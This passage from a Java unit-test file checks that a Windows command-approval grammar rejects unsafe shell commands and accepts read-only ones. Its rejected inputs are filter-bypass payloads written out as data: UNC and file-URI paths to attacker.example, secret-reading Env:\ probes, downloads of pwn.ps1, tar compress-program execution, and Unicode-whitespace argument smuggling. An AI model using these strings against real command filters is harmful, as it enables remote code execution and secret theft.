            "Microsoft.PowerShell.Management\\Test-Path -Path:Env:\\OPERMAND_SECRET",
            "Microsoft.PowerShell.Management\\Test-Path file:\\\\attacker.example\\share\\x",
            "Microsoft.PowerShell.Management\\Test-Path file:\\/attacker.example\\share\\x",
            "Microsoft.PowerShell.Management\\Test-Path file:/\\attacker.example\\share\\x",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest 'http://example.com\u00A0-OutFile\u00A0C:\\temp\\pwn.ps1'",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -UseBasicParsing\u00A0https://example.com",
            "Microsoft.PowerShell.Management\\Get-Service\u202F-Co\u202Flocalhost",
            "tar.exe -tf attacker.example:/a.tar",
            "tar.exe -t --directory --force-local -f attacker.example:a.tar",
            "tar.exe -tf attacker.example:a.tar --directory --force-local",
            "tar.exe -t -C --force-local -f attacker.example:a.tar",
            "tar.exe -tf attacker.example:a.tar -C --force-local",
            "tar.exe -tC --force-local -f attacker.example:a.tar",
            "rsync.exe -n user@attacker.example:/tmp/src /tmp/dst");
        for (String line : unsafeLines) {
            assertThat(analyze(line).completeness()).as(line).isEqualTo(Completeness.INCOMPLETE);
        }

        // Safe read-only invocations remain COMPLETE.
        assertReadsCompletely(List.of(
            reads("git.exe status", "git.exe"),
            reads("git.exe --no-pager status", "git.exe"),
            reads("git.exe diff --stat", "git.exe"),
            reads("git.exe diff -- a.txt", "git.exe"),
            reads("git.exe log --format=%H --", "git.exe"),
            reads("git.exe rev-parse --show-toplevel", "git.exe"),
            reads("git.exe --version", "git.exe"),
            reads("curl.exe --max-time=5 https://example.com", "curl.exe"),
            reads("curl.exe -H 'Accept: application/json' https://example.com", "curl.exe"),
            reads("certutil.exe -hashfile C:\\temp\\in.txt SHA256", "certutil.exe"),
            reads("certutil.exe /hashfile C:\\temp\\in.txt SHA256", "certutil.exe"),
            reads("certutil.exe -verify C:\\temp\\cert.cer", "certutil.exe"),
            reads("certutil.exe -dump C:\\temp\\cert.cer", "certutil.exe"),
            reads("certutil.exe -store -user My", "certutil.exe"),
            reads("certutil.exe -store My 0", "certutil.exe"),
            reads("certutil.exe -verifystore My", "certutil.exe"),
            reads("certutil.exe -?", "certutil.exe"),
            reads("certutil.exe /?", "certutil.exe"),
            reads("Microsoft.PowerShell.Utility\\Format-Table -AutoSize", "microsoft.powershell.utility\\format-table"),
            reads("Microsoft.PowerShell.Utility\\Write-Output 'ok'", "microsoft.powershell.utility\\write-output"),
            reads("Microsoft.PowerShell.Utility\\Write-Output '-literal'", "microsoft.powershell.utility\\write-output"),
            reads("Microsoft.PowerShell.Management\\Test-Path C:\\temp", "microsoft.powershell.management\\test-path"),
            reads("Microsoft.PowerShell.Management\\Test-Path -Path:C:\\temp -ErrorAction Stop", "microsoft.powershell.management\\test-path"),
            reads("Microsoft.PowerShell.Management\\Get-Service -Name:EventLog", "microsoft.powershell.management\\get-service"),
            reads("Microsoft.PowerShell.Management\\Get-Service -- '-Co'", "microsoft.powershell.management\\get-service"),
            reads("Microsoft.PowerShell.Core\\Get-Module -ListAvailable", "microsoft.powershell.core\\get-module"),
            reads("tar.exe --directory=dest -tf a.tar", "tar.exe"),
            reads("tar.exe -t --directory=dest --force-local -f host:a.tar", "tar.exe"),
            reads("tar.exe -t -C dest --force-local -f host:a.tar", "tar.exe"),
            reads("tar.exe --file=C:\\temp\\a.tar -t", "tar.exe"),
            reads("tar.exe -tf a.tar", "tar.exe"),
            reads("tar.exe tf a.tar", "tar.exe"),
            reads("tar.exe", "tar.exe"),
            reads("whoami.exe /user", "whoami.exe"),
            reads("sort.exe --reverse C:\\temp\\in.txt", "sort.exe"),
            reads("sort.exe /R C:\\temp\\in.txt", "sort.exe"),
            reads("sort.exe -- C:\\temp\\in.txt", "sort.exe"),
            reads("wget.exe --spider https://example.com", "wget.exe"),
            reads("rsync.exe --dry-run C:\\src C:\\dst", "rsync.exe"),
            reads("uniq.exe -c C:\\temp\\in.txt", "uniq.exe"),
            reads("sed.exe -n '1,5p' C:\\temp\\f.txt", "sed.exe"),
            reads("awk.exe -F ',' '{print $1}' C:\\temp\\f.txt", "awk.exe"),
            reads("find.exe C:\\temp -name '*.log'", "find.exe"),
            reads("find.exe /I \"ERROR\" C:\\temp\\app.log", "find.exe"),
            reads("git.exe help", "git.exe"),
            reads("git.exe help -a", "git.exe"),
            reads("Microsoft.PowerShell.Utility\\Invoke-WebRequest -Uri https://example.com -UseBasicParsing", "microsoft.powershell.utility\\invoke-webrequest"),
            reads("Microsoft.PowerShell.Utility\\Invoke-WebRequest -Uri:https://example.com -TimeoutSec:5 -MaximumRedirection 2 -UserAgent probe -DisableKeepAlive", "microsoft.powershell.utility\\invoke-webrequest"),
            reads("Microsoft.PowerShell.Utility\\Invoke-WebRequest -- https://example.com", "microsoft.powershell.utility\\invoke-webrequest"),
            reads("Microsoft.PowerShell.Utility\\Invoke-RestMethod -Uri https://api.example.com/health -TimeoutSec 5", "microsoft.powershell.utility\\invoke-restmethod")));

        assertIncomplete(List.of(
            "powershell.exe -FilePath C:\\temp\\run.ps1",
            "powershell.exe -ScriptBlock whoami.exe",
            "custom.exe -OutF C:\\temp\\out.txt",
            "custom.exe -FilePath C:\\temp\\run.ps1",
            "custom.exe -ScriptB whoami.exe",
            "custom.exe -Enco ZQBjAGgAbwA=",
            "sort.exe /o C:\\temp\\out.txt C:\\temp\\in.txt",
            "certutil.exe -encode in.bin out.b64",
            "curl.exe -oC:\\temp\\out.bin https://example.com",
            "tar.exe --to-command=sh -xf a.tar",
            "git.exe --unknown-flag",
            "Microsoft.PowerShell.Utility\\NoVerbCmdlet"));

        for (int zs : new int[] {
            0x00A0, 0x1680, 0x2000, 0x2001, 0x2002, 0x2003, 0x2004, 0x2005,
            0x2006, 0x2007, 0x2008, 0x2009, 0x200A, 0x202F, 0x205F, 0x3000
        }) {
            String ws = Character.toString(zs);
            assertIncomplete(List.of(
                "whoami.exe" + ws + "/all",
                "curl.exe" + ws + "-o" + ws + "out.txt" + ws + "https://example.com",
                "certutil.exe -store Root" + ws + "0" + ws + "out.cer",
                "Microsoft.PowerShell.Management\\Get-Service -Name EventLog" + ws + "-Co" + ws + "evil",
                "tar.exe -t -f a.tar" + ws + "-x"
            ));
        }
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0754")
    @Test
    @DisplayName("Windows UNC/file-URI slash pairs, glued short-option UNC, semicolon PSDrive lists, Invoke-WebRequest provider values, and drive/ADS specs fail closed")
    void windowsUncFileUriProviderAndDriveBoundaries() {
        assertIncomplete(List.of(
            "findstr.exe foo file://attacker.example/share/a.txt",
            "findstr.exe foo file:\\\\attacker.example\\share\\a.txt",
            "findstr.exe foo file:\\/attacker.example/share/a.txt",
            "findstr.exe foo file:/\\attacker.example\\share\\a.txt",
            "findstr.exe foo Microsoft.PowerShell.Core\\FileSystem::C:\\temp\\a.txt",
            "findstr.exe -f\\\\attacker.example\\share\\list.txt foo bar",
            "Microsoft.PowerShell.Management\\Test-Path 'C:\\temp;Env:\\OPERMAND_SECRET'",
            "Microsoft.PowerShell.Management\\Test-Path -Path:'C:\\temp;Registry::HKEY_LOCAL_MACHINE\\Software'",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -Uri https://example.com -UserAgent:Env:\\SECRET",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -Uri https://example.com -UserAgent Env:\\SECRET",
            "tar.exe -tfhost:a.tgz",
            "tar.exe --file=1:a.tar -t",
            "tar.exe --file=C:\\temp\\a.tar:stream -t",
            "rsync.exe -n 1:src C:\\dst",
            "rsync.exe -n C:\\src:ads C:\\dst"
        ));

        assertReadsCompletely(List.of(
            reads("findstr.exe foo file:ab/local.txt", "findstr.exe"),
            reads("findstr.exe foo file:/x/local.txt", "findstr.exe"),
            reads("findstr.exe foo file:\\x\\local.txt", "findstr.exe"),
            reads("findstr.exe foo file:x", "findstr.exe"),
            reads("findstr.exe -", "findstr.exe"),
            reads("findstr.exe '/D:C:\\temp;' foo a.txt", "findstr.exe"),
            reads("findstr.exe /D: foo a.txt", "findstr.exe"),
            reads("Microsoft.PowerShell.Management\\Test-Path ''", "microsoft.powershell.management\\test-path"),
            reads("Microsoft.PowerShell.Management\\Test-Path ';C:\\temp;'", "microsoft.powershell.management\\test-path"),
            reads("tar.exe -tfC:\\pkg\\a.tgz", "tar.exe"),
            reads("tar.exe --version", "tar.exe"),
            reads("tar.exe --help", "tar.exe"),
            reads("tar.exe -tzvf C:\\pkg\\a.tgz", "tar.exe")
        ));
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0755")
    @Test
    @DisplayName("Windows tar.exe requires explicit read-only mode and rejects cross-implementation short flags so bsdtar flags cannot bypass COMMAND_SET")
    void windowsTarStrictReadOnlyAllowlistBlocksBsdtarFlagArityBypass() {
        RuleApprovalPolicy policy = new RuleApprovalPolicy();
        TargetRule rule = new TargetRule(
            new TargetId("win"), TargetConnection.of("a".repeat(64)), new ProfileAlias("writer"), TargetOs.WINDOWS,
            new CommandNames(List.of(new WindowsPolicyName("tar.exe"))), CommandNames.none(),
            Toggle.OFF, Toggle.OFF, Toggle.OFF, Toggle.OFF, SourceContract.NONE
        );
        RuleLookup lookup = new RuleLookup.Rule(rule);

        for (String unsafeTar : List.of(
            "tar.exe -L -c -L --use-compress-program=whoami.exe -f C:\\temp\\rce.tar -C C:\\temp src.txt",
            "tar.exe -H -c -H --use-compress-program=whoami.exe -f C:\\temp\\rce.tar -C C:\\temp src.txt",
            "tar.exe -Lcf C:\\temp\\victim.txt -C C:\\temp src.txt",
            "tar.exe -Hcf C:\\temp\\victim.txt -C C:\\temp src.txt",
            "tar.exe -L --create -f C:\\temp\\victim.txt -C C:\\temp src.txt",
            "tar.exe -L -r -f C:\\temp\\victim.txt -C C:\\temp src.txt",
            "tar.exe -L -u -f C:\\temp\\victim.txt -C C:\\temp src.txt",
            "tar.exe -b -c -f C:\\temp\\victim.txt -C C:\\temp src.txt",
            "tar.exe -bcf 20 C:\\temp\\victim.txt -C C:\\temp src.txt",
            "tar.exe -Ccf C:\\temp\\victim.txt src.txt",
            "tar.exe Lcf C:\\temp\\victim.txt src.txt",
            "tar.exe -f C:\\temp\\a.tar",
            "tar.exe -t -C",
            "tar.exe -t -f",
            "tar.exe -tL -f C:\\temp\\a.tar",
            "tar.exe -tH -f C:\\temp\\a.tar"
        )) {
            CommandText text = new CommandText(unsafeTar);
            CommandLineAnalysis analysis = grammar.analyze(text);
            assertThat(analysis.isComplete()).as(unsafeTar).isFalse();
            assertThat(rule.approves(analysis)).as(unsafeTar).isFalse();
            assertThat(policy.decideCommand(lookup, new ApprovalSubject.ShellCommand(text, analysis), false, false))
                .as(unsafeTar)
                .isEqualTo(DecisionReason.NO_MATCHING_RULE);
        }

        CommandText safeTar = new CommandText("tar.exe -tf C:\\temp\\a.tar");
        CommandLineAnalysis safeAnalysis = grammar.analyze(safeTar);
        assertThat(safeAnalysis.isComplete()).isTrue();
        assertThat(policy.decideCommand(lookup, new ApprovalSubject.ShellCommand(safeTar, safeAnalysis), false, false))
            .isEqualTo(DecisionReason.COMMAND_SET);
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0756")
    @Test
    @DisplayName("Windows ported utilities and PowerShell cmdlets prevent option-value and quoted -- desync bypasses")
    void windowsUtilitiesAndCmdletsBlockOptionArityAndQuotedDoubleDashDesync() {
        RuleApprovalPolicy policy = new RuleApprovalPolicy();
        CommandNames approved = new CommandNames(Stream.of(
            "awk.exe", "gawk.exe", "mawk.exe", "nawk.exe", "git.exe", "sort.exe", "sed.exe",
            "Microsoft.PowerShell.Management\\Get-Service",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest"
        ).map(name -> (io.github.jaeseongs95.opermand.domain.command.PolicyName) new WindowsPolicyName(name)).toList());
        TargetRule rule = new TargetRule(
            new TargetId("win"), TargetConnection.of("a".repeat(64)), new ProfileAlias("writer"), TargetOs.WINDOWS,
            approved, CommandNames.none(), Toggle.OFF, Toggle.OFF, Toggle.OFF, Toggle.OFF, SourceContract.NONE
        );
        RuleLookup lookup = new RuleLookup.Rule(rule);

        List<String> blocked = List.of(
            "awk.exe -F -- -f C:\\temp\\evil.awk C:\\temp\\in.txt",
            "gawk.exe --field-separator -- -oC:\\temp\\pwn.txt '{ print 1 }' C:\\temp\\in.txt",
            "gawk.exe --assign -- -f C:\\temp\\evil.awk C:\\temp\\in.txt",
            "mawk.exe -F -- -f C:\\temp\\evil.awk C:\\temp\\in.txt",
            "nawk.exe -v -- -f C:\\temp\\evil.awk C:\\temp\\in.txt",
            "git.exe for-each-ref --format -- --help",
            "git.exe for-each-ref --count -- --help",
            "git.exe log -n -- --help",
            "sort.exe --key -- -o C:\\temp\\pwn.txt C:\\temp\\in.txt",
            "sort.exe -t -- -o C:\\temp\\pwn.txt C:\\temp\\in.txt",
            "sort.exe -rk -- -o C:\\temp\\pwn.txt C:\\temp\\in.txt",
            "sort.exe --key /o C:\\temp\\pwn.txt C:\\temp\\in.txt",
            "sed.exe -n 'p' -l",
            "findstr.exe -k:v=\\\\server\\share",
            "findstr.exe -k=v:\\\\server\\share",
            "Microsoft.PowerShell.Management\\Get-Service -Name '--' -ComputerName localhost",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -UserAgent '--' -OutFile C:\\temp\\pwn.ps1 -Uri https://example.com",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest '--' -Credential admin https://example.com"
        );
        for (String line : blocked) {
            CommandText text = new CommandText(line);
            CommandLineAnalysis analysis = grammar.analyze(text);
            assertThat(analysis.isComplete()).as(line).isFalse();
            assertThat(policy.decideCommand(lookup, new ApprovalSubject.ShellCommand(text, analysis), false, false))
                .as(line)
                .isEqualTo(DecisionReason.NO_MATCHING_RULE);
        }

        for (String safe : List.of(
            "awk.exe -F ',' '{ print $1 }' C:\\temp\\in.txt",
            "git.exe for-each-ref --format '%(refname)' --count 3",
            "sort.exe -k '1,1' C:\\temp\\in.txt",
            "Microsoft.PowerShell.Management\\Get-Service -Name '--'",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -Uri https://example.com -UserAgent probe"
        )) {
            CommandText text = new CommandText(safe);
            CommandLineAnalysis analysis = grammar.analyze(text);
            assertThat(analysis.isComplete()).as(safe).isTrue();
            assertThat(policy.decideCommand(lookup, new ApprovalSubject.ShellCommand(text, analysis), false, false))
                .as(safe)
                .isEqualTo(DecisionReason.COMMAND_SET);
        }
    }
}
